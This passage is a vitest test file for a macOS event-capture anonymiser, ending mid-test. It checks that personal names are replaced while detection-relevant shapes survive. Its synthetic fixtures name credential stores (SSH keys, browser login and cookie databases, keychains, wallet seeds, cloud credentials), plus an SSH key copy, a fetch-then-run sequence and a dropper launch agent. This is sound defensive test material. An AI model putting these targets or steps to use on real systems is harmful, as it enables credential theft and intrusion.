import { spawnSync } from 'node:child_process';
import fs from 'node:fs';
import path from 'node:path';
import { describe, expect, test } from 'vitest';
import { buildModel } from '../src/model/builder';
import { esBtm, esClone, esCreate, esExec, esFork, esProc } from './clean-fixture';
import { events, JDOE_ENV, JQ, keyed, lines, parseKey, runClean, SYNTHETIC, synthLines, sysProc, tmpDir, userProc, zsh } from './clean-helpers';
import { findingSignature } from './helpers';

// The capture cleaner on names: paths, seeds and account names, emails, hosts and URLs.
// ---- paths ------------------------------------------------------------------------------------------------------
describe.skipIf(!fs.existsSync(JQ))('paths', () => {
  const planted = [
    '/Users/jdoe/Documents/Board – Q3 "final"/Q3-acquisition.pdf',
    '/Users/jdoe/Desktop/Merger/notes.txt',
    '/Users/jdoe/Library/Application Support/Microsoft/Office/AutoRecovery/Offer.docx',
    '/Users/jdoe/Library/Group Containers/UBF8T346G9.Office/Budget.xlsx',
    '/Users/Shared/Payroll.xlsx',
    '/Volumes/Jdoe Passport/Clients/acme.pdf',
    '/tmp/Board.key',
    '/var/folders/ab/cdef/T/TemporaryItems/Notes.txt',
    '/System/Volumes/Data/Users/jdoe/Desktop/Merger/notes.txt',
  ];
  const open = sysProc(310, '/usr/bin/open');
  const leakInput = [
    ...planted.map((p, i) => esCreate(zsh, { path: p }, i + 1)),
    esCreate(zsh, { dir: '/Users/jdoe/Documents/Board', filename: 'Minutes.pages' }, 20),
    esExec(zsh, open, { args: ['open', '~/Documents/Offsite.txt', '--out=/Users/jdoe/Desktop/Merger/plan.key',
      '-I/Users/jdoe/Clearance/include', '@/tmp/Kickoff.rsp', 'cc -I/Users/jdoe/Clearance a.c | tee log'], cwd: '/Users/jdoe/Desktop/Merger', env: JDOE_ENV, seq: 21 }),
  ].join('\n') + '\n';

  test('home, shared, volume and temp names become placeholders', () => {
    const r = runClean(['clean', '-o', '-'], { input: leakInput });
    expect(r.status, r.stderr).toBe(0);
    const out = r.out.toLowerCase();
    for (const s of ['jdoe', 'board', 'q3', 'acquisition', 'merger', 'notes.txt', 'offer', 'budget', 'payroll', 'passport',
      'clients', 'acme', 'minutes', 'offsite', 'plan.key', 'clearance', 'kickoff']) expect(out, s).not.toContain(s);
    expect(keyed(r.key, 'user')).toEqual(new Map([['jdoe', 'user1']]));
    expect(keyed(r.key, 'volume')).toEqual(new Map([['Jdoe Passport', 'vol1']]));
    const names = keyed(r.key, 'name');
    for (const n of ['Board – Q3 "final"', 'Q3-acquisition.pdf', 'Merger', 'notes.txt', 'Offer.docx', 'Budget.xlsx', 'Payroll.xlsx',
      'Clients', 'acme.pdf', 'Board.key', 'Notes.txt', 'Board', 'Minutes.pages', 'Offsite.txt', 'plan.key']) expect(names.has(n), n).toBe(true);
    expect(names.get('Q3-acquisition.pdf')).toMatch(/^name\d+\.pdf$/);
    expect(names.get('Board – Q3 "final"')).toMatch(/^name\d+$/);
    const ev = events(r.out);
    const paths = ev.slice(0, planted.length).map(e => e.event.create.destination.existing_file.path as string);
    expect(paths[0]).toBe(`/Users/user1/Documents/${names.get('Board – Q3 "final"')}/${names.get('Q3-acquisition.pdf')}`);
    // The first name below a ~/Library structure folder is the app's (Microsoft); what it keeps below is cleaned.
    expect(paths[2]).toMatch(/^\/Users\/user1\/Library\/Application Support\/Microsoft\/name\d+\/name\d+\/name\d+\.docx$/);
    expect(paths[3]).toMatch(/^\/Users\/user1\/Library\/Group Containers\/UBF8T346G9\.Office\/name\d+\.xlsx$/);
    expect(paths[4]).toMatch(/^\/Users\/Shared\/name\d+\.xlsx$/);
    expect(paths[5]).toMatch(/^\/Volumes\/vol1\/name\d+\/name\d+\.pdf$/);
    expect(paths[6]).toMatch(/^\/tmp\/name\d+\.key$/);
    expect(paths[7]).toMatch(/^\/var\/folders\/ab\/cdef\/T\/TemporaryItems\/name\d+\.txt$/);
    expect(paths[8]).toBe(`/System/Volumes/Data${paths[1]}`);
    // A new file's separate name is cleaned as the last name of its folder.
    const np = ev[planted.length]!.event.create.destination.new_path;
    expect(np.dir.path).toBe(`/Users/user1/Documents/${names.get('Board')}`);
    expect(np.filename).toBe(names.get('Minutes.pages'));
    expect(ev[planted.length]!.event.create).not.toHaveProperty('acl');
    // ~/ paths and paths after = are cleaned too; arguments keep their count and order.
    const exec = ev[planted.length + 1]!.event.exec;
    // A path glued to an option (-I/…, @/…) is found too, when it is in a cleaned place.
    expect(exec.args).toEqual(['open', `~/Documents/${names.get('Offsite.txt')}`, `--out=/Users/user1/Desktop/${names.get('Merger')}/${names.get('plan.key')}`,
      `-I/Users/user1/${names.get('Clearance')}/include`, `@/tmp/${names.get('Kickoff.rsp')}`, `cc -I/Users/user1/${names.get('Clearance')} a.c | tee log`]);
    expect(exec.cwd.path).toBe(`/Users/user1/Desktop/${names.get('Merger')}`);
  });

  test('the names the credential checks read survive: browser, keychain, Notes, wallet, SSH keys and cloud credentials', () => {
    // credential-store-copy reads these file and folder names. A cleaned capture that turned `.ssh/id_rsa` into `.name1/name2`
    // could never raise it, so they are kept as the standard names they are; the account and any other name are still cleaned.
    const stores = [
      '/Users/jdoe/Library/Keychains/login.keychain-db',
      '/Users/jdoe/Library/Keychains/keychain-2.db',
      '/Users/jdoe/Library/Application Support/Google/Chrome/Default/Login Data',
      '/Users/jdoe/Library/Application Support/Google/Chrome/Default/Login Data-journal',
      '/Users/jdoe/Library/Application Support/Google/Chrome/Default/Cookies-wal',
      '/Users/jdoe/Library/Application Support/Google/Chrome/Default/Web Data',
      '/Users/jdoe/Library/Application Support/Google/Chrome/Local State',
      '/Users/jdoe/Library/Cookies/Cookies.binarycookies',
      '/Users/jdoe/Library/Application Support/Firefox/Profiles/x.default/key4.db',
      '/Users/jdoe/Library/Application Support/Firefox/Profiles/x.default/logins.json',
      '/Users/jdoe/Library/Application Support/Firefox/Profiles/x.default/cookies.sqlite-wal',
      '/Users/jdoe/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite',
      '/Users/jdoe/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite-shm',
      '/Users/jdoe/Library/Application Support/Exodus/exodus.wallet/seed.seco',
      '/Users/jdoe/.ssh/id_rsa', '/Users/jdoe/.ssh/id_ed25519', '/Users/jdoe/.ssh/id_ecdsa', '/Users/jdoe/.ssh/id_dsa',
      '/Users/jdoe/.aws/credentials', '/Users/jdoe/.kube/config', '/Users/jdoe/.docker/config.json',
      '/Users/jdoe/.config/gcloud/credentials.db', '/Users/jdoe/.config/gcloud/application_default_credentials.json',
      '/Users/jdoe/.config/gcloud/access_tokens.db', '/Users/jdoe/.netrc', '/Users/jdoe/.git-credentials',
      '/Users/jdoe/.docks/.ssh/id_rsa', '/tmp/loot/.aws/credentials',
    ];
    const input = [
      ...stores.map((p, i) => esCreate(zsh, { path: p }, i + 1)),
      esClone(zsh, '/Users/jdoe/.ssh/id_rsa', '/Users/jdoe/.docks/.ssh', 'id_rsa', stores.length + 1),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const ev = events(r.out);
    // The account name is cleaned and the credential names are not; the folder `.docks` is a name of the person's own and is cleaned.
    const kept = (p: string) => p.replace('/Users/jdoe/', '/Users/user1/');
    stores.forEach((p, i) => {
      const got = ev[i]!.event.create.destination.existing_file.path as string;
      if (p.includes('.docks')) expect(got).toMatch(/^\/Users\/user1\/\.name\d+\/\.ssh\/id_rsa$/);
      else if (p.startsWith('/tmp/loot')) expect(got).toMatch(/^\/tmp\/name\d+\/\.aws\/credentials$/);
      // Below `Application Support/<vendor>/` the app's own folders (Chrome, Default, Profiles) are cleaned; the rules read the file name.
      else if (p.includes('/Application Support/')) { expect(got.startsWith('/Users/user1/Library/Application Support/'), p).toBe(true); expect(got.split('/').pop(), p).toBe(p.split('/').pop()); }
      else expect(got, p).toBe(kept(p));
    });
    const clone = ev[stores.length]!.event.clone;
    expect(clone.source.path).toBe('/Users/user1/.ssh/id_rsa');
    expect(clone.target_dir.path).toMatch(/^\/Users\/user1\/\.name\d+\/\.ssh$/);
    expect(clone.target_name).toBe('id_rsa');
    expect(r.out).not.toContain('jdoe');
  });

  test('other names near the credential ones are still cleaned', () => {
    const input = [
      esCreate(zsh, { path: '/Users/jdoe/Clients/Acme Corp/.ssh/id_rsa_acme' }, 1),
      esCreate(zsh, { path: '/Users/jdoe/Clients/Acme Corp/credentials/passwords.txt' }, 2),
      esCreate(zsh, { path: '/Users/jdoe/Documents/Acme notes.pdf' }, 3),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    expect(r.out).not.toMatch(/Acme|acme|passwords/);
    const ev = events(r.out);
    expect(ev[0]!.event.create.destination.existing_file.path).toMatch(/^\/Users\/user1\/name\d+\/name\d+\/\.ssh\/name\d+$/);
    expect(ev[1]!.event.create.destination.existing_file.path).toMatch(/^\/Users\/user1\/name\d+\/name\d+\/credentials\/name\d+\.txt$/);
  });

  test('the same name gets the same placeholder in every field', () => {
    const backup = userProc(320, '/usr/local/bin/backup');
    const btmd = sysProc(330, '/System/Library/PrivateFrameworks/BackgroundTaskManagement.framework/Resources/backgroundtaskmanagementd');
    const input = [
      esCreate(zsh, { path: '/Users/jdoe/Documents/Q3-acquisition.pdf' }, 1),
      esExec(zsh, backup, { args: ['backup', '/tmp/Q3-acquisition.pdf', 'sh', '-c', 'cp "/Users/jdoe/Board Q3/Q3-acquisition.pdf" /tmp/x'], cwd: '/Volumes/Jdoe Passport/Q3-acquisition.pdf', env: JDOE_ENV, seq: 2 }),
      esBtm(btmd, { itemUrl: 'file:///Users/jdoe/Downloads/Q3-acquisition.pdf', executablePath: '/usr/local/bin/backup', itemType: 1 }, 3),
      esCreate(zsh, { path: '/Users/jdoe/Board Q3/notes.txt' }, 4),
      esBtm(btmd, { itemUrl: 'file:///Users/jdoe/Board%20Q3/notes.txt', executablePath: '/usr/local/bin/backup', itemType: 1 }, 5),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const rows = parseKey(r.key).filter(k => k.real === 'Q3-acquisition.pdf');
    expect(rows).toHaveLength(1);
    const ph = rows[0]!.placeholder;
    expect(ph).toMatch(/^name\d+\.pdf$/);
    const board = keyed(r.key, 'name').get('Board Q3')!;
    const ev = events(r.out);
    expect(ev[0]!.event.create.destination.existing_file.path).toBe(`/Users/user1/Documents/${ph}`);
    expect(ev[1]!.event.exec.cwd.path).toBe(`/Volumes/vol1/${ph}`);
    expect(ev[1]!.event.exec.args).toEqual(['backup', `/tmp/${ph}`, 'sh', '-c', `cp "/Users/user1/${board}/${ph}" /tmp/${keyed(r.key, 'name').get('x')}`]);
    expect(ev[2]!.event.btm_launch_item_add.item.item_url).toBe(`file:///Users/user1/Downloads/${ph}`);
    // A file URL is read name by name with its %-escapes undone, so a name in it matches the same name in a path.
    expect(ev[4]!.event.btm_launch_item_add.item.item_url).toBe(`file:///Users/user1/${board}/${keyed(r.key, 'name').get('notes.txt')}`);
    expect(r.out).not.toContain('Q3');
  });

  test('shapes the rules need survive', () => {
    const agent = userProc(340, '/Users/jdoe/Applications/Foo.app/Contents/MacOS/Foo', { teamId: 'ABCDE12345', signingId: 'com.foo.Foo' });
    const translocated = '/private/var/folders/ab/cdef/T/AppTranslocation/0E7A1C2B-5D4F-4A3B-9C8D-112233445566/d/Foo.app/Contents/MacOS/Foo';
    const moved = userProc(341, translocated, { teamId: 'ABCDE12345', signingId: 'com.foo.Foo' });
    const btmd = sysProc(330, '/System/Library/PrivateFrameworks/BackgroundTaskManagement.framework/Resources/backgroundtaskmanagementd');
    const curl = sysProc(342, '/usr/bin/curl');
    const input = [
      esCreate(zsh, { path: '/Users/jdoe/Downloads/setup.pkg' }, 1),
      esCreate(zsh, { path: '/Users/Shared/drop.txt' }, 2),
      esCreate(zsh, { path: '/Users/jdoe/Projects/.hidden/x' }, 3),
      esCreate(zsh, { path: '/Users/jdoe/Projects/node_modules/.bin/tool' }, 4),
      esCreate(zsh, { path: '/Users/jdoe/Projects/.git/hooks/pre-commit' }, 5),
      esCreate(zsh, { path: '/Users/jdoe/Library/LaunchAgents/com.jdoe.agent.plist' }, 6),
      esBtm(btmd, { itemUrl: 'file:///Users/jdoe/Library/LaunchAgents/com.jdoe.agent.plist', executablePath: '/Users/jdoe/Applications/Foo.app/Contents/MacOS/Foo', itemType: 1 }, 7),
      esExec(zsh, agent, { args: ['/Users/jdoe/Applications/Foo.app/Contents/MacOS/Foo'], cwd: '/var/folders/ab/cdef/T/', env: JDOE_ENV, seq: 8 }),
      esExec(zsh, moved, { args: [translocated], cwd: '/', env: JDOE_ENV, seq: 9 }),
      // Names that look like bundle IDs, but in Documents: a person's files, not an app's.
      esCreate(zsh, { path: '/Users/jdoe/Documents/first.last.resume.pdf' }, 10),
      esCreate(zsh, { path: '/Users/jdoe/Documents/com.acme.secret-plan.docx' }, 11),
      // Home folders named like system ones do not change system paths.
      esCreate(zsh, { path: '/Users/jdoe/homebrew/bin/tool' }, 12),
      esCreate(zsh, { path: '/Users/jdoe/Projects/usr/lib/System/x' }, 13),
      esExec(zsh, curl, { args: ['curl', '-o', '/usr/lib/libz.dylib'], cwd: '/System/Library/Frameworks', env: JDOE_ENV, seq: 14 }),
      esCreate(zsh, { path: '/Users/jdoe/Library/Developer/Xcode/DerivedData/App-abc/Build/x' }, 15),
    ].join('\n') + '\n';
    const raw = lines(input);
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const ev = events(r.out);
    const created = (i: number): string => ev[i]!.event.create.destination.existing_file.path as string;
    expect(created(0)).toMatch(/^\/Users\/user1\/Downloads\/name\d+\.pkg$/);
    expect(created(1)).toMatch(/^\/Users\/Shared\/name\d+\.txt$/);
    expect(created(2)).toMatch(/^\/Users\/user1\/name\d+\/\.name\d+\/name\d+$/);
    expect(created(3)).toMatch(/^\/Users\/user1\/name\d+\/node_modules\/\.name\d+\/name\d+$/);
    expect(created(4)).toMatch(/^\/Users\/user1\/name\d+\/\.git\/name\d+\/name\d+$/);
    expect(created(5)).toBe('/Users/user1/Library/LaunchAgents/com.user1.agent.plist');
    expect(ev[6]!.event.btm_launch_item_add.item.item_url).toBe('file:///Users/user1/Library/LaunchAgents/com.user1.agent.plist');
    expect(ev[6]!.event.btm_launch_item_add.executable_path).toBe('/Users/user1/Applications/Foo.app/Contents/MacOS/Foo');
    expect(ev[7]!.event.exec.target.executable.path).toBe('/Users/user1/Applications/Foo.app/Contents/MacOS/Foo');
    expect(ev[7]!.event.exec.cwd.path).toBe('/var/folders/ab/cdef/T/');
    expect(ev[8]!.event.exec.target.executable.path).toBe(translocated);
    expect(ev[8]!.event.exec.args).toEqual([translocated]);
    expect(created(9)).toMatch(/^\/Users\/user1\/Documents\/name\d+\.pdf$/);
    expect(created(10)).toMatch(/^\/Users\/user1\/Documents\/name\d+\.docx$/);
    expect(created(11)).toMatch(/^\/Users\/user1\/name\d+\/bin\/name\d+$/);
    expect(created(12)).toMatch(/^\/Users\/user1\/name\d+\/usr\/lib\/System\/name\d+$/);
    expect(ev[13]!.event.exec.args).toEqual(['curl', '-o', '/usr/lib/libz.dylib']);
    expect(ev[13]!.event.exec.cwd.path).toBe('/System/Library/Frameworks');
    expect(created(14)).toMatch(/^\/Users\/user1\/Library\/Developer\/name\d+\/DerivedData\/name\d+\/name\d+\/name\d+$/);
    // PATH lists are cleaned entry by entry.
    expect(ev[7]!.event.exec.env).toContain('HOME=/Users/user1');
    expect(ev[7]!.event.exec.env.find((e: string) => e.startsWith('PATH='))).toMatch(/^PATH=\/usr\/bin:\/bin:\/Users\/user1\/\.name\d+\/shims$/);
    expect(findingSignature(buildModel(lines(r.out)))).toEqual(findingSignature(buildModel(raw)));
  });

  test('programs that ran keep their names', () => {
    // Each program runs in its own process: a shell child (pid N) execs it (pid N, a new pidversion).
    const child = (pid: number): ReturnType<typeof esProc> => esProc({ pid, path: '/bin/zsh', platform: true, signingId: 'com.apple.zsh', ppid: 300 });
    const image = (pid: number, p: string): ReturnType<typeof esProc> => userProc(pid, p, { pidversion: pid + 2000 });
    const input = [
      esExec(child(400), image(400, '/Users/jdoe/homebrew/bin/curl'), { args: ['curl', '-o', 'x', 'https://example.com/a.py'], cwd: '/Users/jdoe/Downloads', env: JDOE_ENV, seq: 1 }),
      esExec(child(401), image(401, '/Users/jdoe/.pyenv/shims/python3'), { args: ['python3'], cwd: '/Users/jdoe/Downloads', env: JDOE_ENV, stdinPipe: true, seq: 2 }),
      esExec(child(402), image(402, '/Users/jdoe/.nvm/versions/node/v22.0.0/bin/node'), { args: ['node', '-e', 'require("child_process")'], cwd: '/Users/jdoe/Projects', env: JDOE_ENV, seq: 3 }),
      esExec(child(403), image(403, '/Users/jdoe/Downloads/Zoom_Installer'), { args: ['/Users/jdoe/Downloads/Zoom_Installer'], cwd: '/Users/jdoe/Downloads', env: JDOE_ENV, seq: 4 }),
      // From now on these names stay, in any path.
      esCreate(zsh, { path: '/Users/jdoe/Documents/Zoom_Installer' }, 5),
      esCreate(zsh, { path: '/Users/jdoe/Documents/curl/node' }, 6),
    ].join('\n') + '\n';
    const raw = lines(input);
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const ev = events(r.out);
    expect(ev.map(e => e.event.exec?.target.executable.path)).toEqual([
      '/Users/user1/homebrew/bin/curl'.replace('homebrew', keyed(r.key, 'name').get('homebrew')!),
      expect.stringMatching(/^\/Users\/user1\/\.name\d+\/shims\/python3$/),
      expect.stringMatching(/^\/Users\/user1\/\.name\d+\/versions\/node\/name\d+\/bin\/node$/),
      '/Users/user1/Downloads/Zoom_Installer',
      undefined, undefined,
    ]);
    expect(ev[3]!.event.exec.args).toEqual(['/Users/user1/Downloads/Zoom_Installer']);
    expect(ev[4]!.event.create.destination.existing_file.path).toBe('/Users/user1/Documents/Zoom_Installer');
    expect(ev[5]!.event.create.destination.existing_file.path).toBe('/Users/user1/Documents/curl/node');
    const sig = findingSignature(buildModel(raw));
    expect(sig.size).toBeGreaterThan(2);
    expect(findingSignature(buildModel(lines(r.out)))).toEqual(sig);
  });

  // Read from standard input there is no prescan, so the name is only known as a program once it has run.
  test('without the prescan, a name that had a placeholder before its program ran keeps it in the key, and is kept from then on', () => {
    const child = esProc({ pid: 410, path: '/bin/zsh', platform: true, signingId: 'com.apple.zsh', ppid: 300 });
    const dropper = userProc(410, '/Users/jdoe/Downloads/Zoom_Installer', { pidversion: 2410 });
    const input = [
      esCreate(zsh, { path: '/Users/jdoe/Downloads/Zoom_Installer' }, 1),
      esExec(child, dropper, { args: ['/Users/jdoe/Downloads/Zoom_Installer'], cwd: '/Users/jdoe/Downloads', env: JDOE_ENV, seq: 2 }),
      esCreate(zsh, { path: '/Users/jdoe/Downloads/Zoom_Installer' }, 3),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-i', '-', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const ph = keyed(r.key, 'name').get('Zoom_Installer');
    expect(ph).toMatch(/^name\d+$/);
    const ev = events(r.out);
    expect(ev[0]!.event.create.destination.existing_file.path).toBe(`/Users/user1/Downloads/${ph}`);
    expect(ev[1]!.event.exec.target.executable.path).toBe('/Users/user1/Downloads/Zoom_Installer');
    expect(ev[2]!.event.create.destination.existing_file.path).toBe('/Users/user1/Downloads/Zoom_Installer');
  });

  test('a volume named like a standard folder does not rename that folder in a home', () => {
    const child = esProc({ pid: 420, path: '/bin/zsh', platform: true, signingId: 'com.apple.zsh', ppid: 300 });
    const tool = userProc(420, '/Users/jdoe/Downloads/tool', { pidversion: 2420 });
    const input = [
      esCreate(zsh, { path: '/Volumes/Downloads/x' }, 1),
      esExec(child, tool, { args: ['/Users/jdoe/Downloads/tool'], cwd: '/Users/jdoe/Downloads', env: JDOE_ENV, seq: 2 }),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const ev = events(r.out);
    expect(ev[0]!.event.create.destination.existing_file.path).toMatch(/^\/Volumes\/vol1\/name\d+$/);
    expect(ev[1]!.event.exec.target.executable.path).toBe('/Users/user1/Downloads/tool');
    expect(ev[1]!.event.exec.cwd.path).toBe('/Users/user1/Downloads');
    expect(findingSignature(buildModel(lines(r.out)))).toEqual(findingSignature(buildModel(lines(input))));
  });

  test('a launch agent plist keeps its name in its path and its %-escaped registration URL, and the findings stay', () => {
    const btmd = sysProc(330, '/System/Library/PrivateFrameworks/BackgroundTaskManagement.framework/Resources/backgroundtaskmanagementd');
    const sh = sysProc(350, '/bin/sh');
    const input = [
      esCreate(sh, { path: '/Users/jdoe/Library/LaunchAgents/My Agent.plist' }, 1),
      esBtm(btmd, { itemUrl: 'file:///Users/jdoe/Library/LaunchAgents/My%20Agent.plist', executablePath: '/Users/jdoe/Downloads/Zoom_Installer', itemType: 1 }, 2),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const ev = events(r.out);
    expect(ev[0]!.event.create.destination.existing_file.path).toBe('/Users/user1/Library/LaunchAgents/My Agent.plist');
    expect(ev[1]!.event.btm_launch_item_add.item.item_url).toBe('file:///Users/user1/Library/LaunchAgents/My%20Agent.plist');
    expect(findingSignature(buildModel(lines(r.out)))).toEqual(findingSignature(buildModel(lines(input))));
  });

  test('app and vendor folders under ~/Library are kept, what they hold is cleaned, and system places keep their names', () => {
    const input = [
      esCreate(zsh, { path: '/Users/jdoe/Library/Application Support/Slack/storage/Secret Plan.json' }, 1),
      esCreate(zsh, { path: '/Users/jdoe/Library/Mail/V10/Inbox Board.emlx' }, 2),
      esCreate(zsh, { path: '/Users/jdoe/homebrew/x' }, 3),
      esCreate(zsh, { path: '/opt/homebrew/bin/brew' }, 4),
      esCreate(zsh, { path: '/Library/Application Support/Slack/y' }, 5),
      esCreate(zsh, { path: '/Library/Logs/jdoe/com.jdoe.helper.log' }, 6),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const p = events(r.out).map(e => e.event.create.destination.existing_file.path as string);
    expect(p[0]).toMatch(/^\/Users\/user1\/Library\/Application Support\/Slack\/name\d+\/name\d+\.json$/);
    expect(p[1]).toMatch(/^\/Users\/user1\/Library\/Mail\/name\d+\/name\d+\.emlx$/);
    expect(p[2]).toMatch(/^\/Users\/user1\/name\d+\/name\d+$/);
    // In system and app places only account names are replaced, not names mapped in a home.
    expect(p[3]).toBe('/opt/homebrew/bin/brew');
    expect(p[4]).toBe('/Library/Application Support/Slack/y');
    expect(p[5]).toBe('/Library/Logs/user1/com.user1.helper.log');
  });

  test('names that only look like bundle IDs or team groups are a person\'s files', () => {
    const mail = '/Users/jdoe/Library/Containers/com.apple.mail/Data/Library/Mail Downloads/0A1B2C3D-0000-1111-2222-333344445555';
    const input = [
      esCreate(zsh, { path: `${mail}/CONTRACT01.pdf` }, 1),
      esCreate(zsh, { path: `${mail}/me.and.jane.smith.jpg` }, 2),
      esCreate(zsh, { path: '/tmp/it.budget.cuts.xlsx' }, 3),
      esCreate(zsh, { path: '/private/tmp/com.apple.launchd.AbC123/Listeners' }, 4),
      esCreate(zsh, { path: '/Users/jdoe/Documents/AppTranslocation/Board Secrets.pdf' }, 5),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const p = events(r.out).map(e => e.event.create.destination.existing_file.path as string);
    expect(p[0]).toMatch(/^\/Users\/user1\/Library\/Containers\/com\.apple\.mail\/Data\/Library\/name\d+\/name\d+\/name\d+\.pdf$/);
    expect(p[1]).toMatch(/\/name\d+\.jpg$/);
    expect(p[2]).toMatch(/^\/tmp\/name\d+\.xlsx$/);
    expect(p[3]).toMatch(/^\/private\/tmp\/com\.apple\.launchd\.AbC123\/name\d+$/);
    expect(p[4]).toMatch(/^\/Users\/user1\/Documents\/name\d+\/name\d+\.pdf$/);
    for (const s of ['CONTRACT01', 'jane', 'budget', 'Secrets']) expect(r.out).not.toContain(s);
  });

  test('a & in a path does not cut it, in an argument, an environment value or a path field', () => {
    const open = sysProc(311, '/usr/bin/open');
    const input = esExec(zsh, open, {
      args: ['open', '/Users/jdoe/Documents/M&A Plan/Board Deck.pdf', '--in=/Users/jdoe/Documents/P&L 2026.xlsx'],
      cwd: '/Users/jdoe/R&D/Prototype', env: [...JDOE_ENV, 'OLDPWD=/Users/jdoe/R&D/Prototype'], seq: 1,
    }) + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const names = keyed(r.key, 'name');
    for (const n of ['M&A Plan', 'Board Deck.pdf', 'P&L 2026.xlsx', 'R&D', 'Prototype']) expect(names.has(n), n).toBe(true);
    const exec = events(r.out)[0]!.event.exec;
    expect(exec.args).toEqual(['open', `/Users/user1/Documents/${names.get('M&A Plan')}/${names.get('Board Deck.pdf')}`,
      `--in=/Users/user1/Documents/${names.get('P&L 2026.xlsx')}`]);
    expect(exec.cwd.path).toBe(`/Users/user1/${names.get('R&D')}/${names.get('Prototype')}`);
    expect(exec.env).toContain(`OLDPWD=${exec.cwd.path}`);
  });

  test('a path with extra leading slashes, or ~name/, is cleaned; a URL is left for the host step', () => {
    const open = sysProc(312, '/usr/bin/open');
    const input = esExec(zsh, open, {
      args: ['open', '//Users/jdoe/Documents/Board.pdf', '~jdoe/Documents/Payroll.xlsx', 'https://example.com/a'],
      cwd: '//Users/jdoe/Secret', env: JDOE_ENV, seq: 1,
    }) + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const names = keyed(r.key, 'name');
    const exec = events(r.out)[0]!.event.exec;
    expect(exec.args).toEqual(['open', `//Users/user1/Documents/${names.get('Board.pdf')}`, `~user1/Documents/${names.get('Payroll.xlsx')}`,
      `https://example.com/${names.get('a')}`]);
    expect(exec.cwd.path).toBe(`//Users/user1/${names.get('Secret')}`);
  });

  test('what follows a system path in a chained or quoted string is cleaned', () => {
    const sh = sysProc(313, '/bin/sh');
    const chained = ['/usr/bin/x;/Users/jdoe/Secret', '/usr/bin/x&&/Users/jdoe/Secret', '/usr/bin/x<>/Users/jdoe/Secret3',
      'FOO=/bin/ls;/Users/jdoe/Secret3', '/usr/bin/open "/Users/jdoe/Quoted Secret/z"'];
    const input = esExec(zsh, sh, { args: ['sh', ...chained], cwd: '/', env: [...JDOE_ENV, 'DYLD_LIBRARY_PATH=/bin/ls;/Users/jdoe/Secret3'], seq: 1 }) + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const names = keyed(r.key, 'name');
    const exec = events(r.out)[0]!.event.exec;
    expect(exec.args).toEqual(['sh', `/usr/bin/x;/Users/user1/${names.get('Secret')}`, `/usr/bin/x&&/Users/user1/${names.get('Secret')}`,
      `/usr/bin/x<>/Users/user1/${names.get('Secret3')}`, `FOO=/bin/ls;/Users/user1/${names.get('Secret3')}`,
      `/usr/bin/open "/Users/user1/${names.get('Quoted Secret')}/${names.get('z')}"`]);
    expect(exec.env).toContain(`DYLD_LIBRARY_PATH=/bin/ls;/Users/user1/${names.get('Secret3')}`);
    expect(r.out).not.toMatch(/jdoe|Secret/);
  });

  test('~root/ and other system accounts get no account placeholder, so /var/root stays', () => {
    const input = [
      esCreate(zsh, { path: '/Users/jdoe/x' }, 1),
      esExec(zsh, sysProc(314, '/usr/bin/open'), { args: ['open', '~root/Library/x', '~_www/y', '~jdoe/Documents/z.txt'], cwd: '/', env: JDOE_ENV, seq: 2 }),
      esCreate(zsh, { path: '/var/root/Library/LaunchDaemons/y.plist' }, 3),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    expect(keyed(r.key, 'user')).toEqual(new Map([['jdoe', 'user1']]));
    const ev = events(r.out);
    expect(ev[1]!.event.exec.args.slice(1, 3)).toEqual(['~root/Library/x', `~_www/${keyed(r.key, 'name').get('y')}`]);
    expect(ev[2]!.event.create.destination.existing_file.path).toBe('/var/root/Library/LaunchDaemons/y.plist');
  });

  test('a name placeholder keeps only a common file extension, never a personal word or an account name', () => {
    const input = [
      esCreate(zsh, { path: '/Users/jdoe/x' }, 1),
      esCreate(zsh, { path: '/Users/Shared/Jane.Smith/notes.jdoe' }, 2),
      esCreate(zsh, { path: '/Users/Shared/Board.pdf' }, 3),
    ].join('\n') + '\n';
    const r = runClean(['clean', '-o', '-'], { input });
    expect(r.status, r.stderr).toBe(0);
    const names = keyed(r.key, 'name');
    expect(names.get('Jane.Smith')).toMatch(/^name\d+$/);
    expect(names.get('notes.jdoe')).toMatch(/^name\d+$/);
    expect(names.get('Board.pdf')).toMatch(/^name\d+\.pdf$/);
    expect(r.out).not.toMatch(/smith|jdoe/i);
  });

  test('same findings: the synthetic-lab fixture and the lab script\'s synthetic capture', () => {
    const lab = spawnSync('/bin/bash', [path.resolve(__dirname, '..', 'scripts', 'ficus-lab.sh'), 'synthetic', '--stdout']).stdout.toString('utf8');
    for (const [input, user] of [[fs.readFileSync(SYNTHETIC, 'utf8'), 'alice'], [lab, 'learner']] as const) {
      const r = runClean(['clean', '-o', '-'], { input });
      expect(r.status, r.stderr).toBe(0);
      expect(keyed(r.key, 'user').get(user)).toBe('user1');
      const raw = findingSignature(buildModel(lines(input)));
      expect(raw.size).toBeGreaterThan(5);
      expect(findingSignature(buildModel(lines(r.out)))).toEqual(raw);
    }
  });

  test('same output every run, for the same input and a fresh key', () => {
    const a = runClean(['clean', '-o', '-'], { input: leakInput });
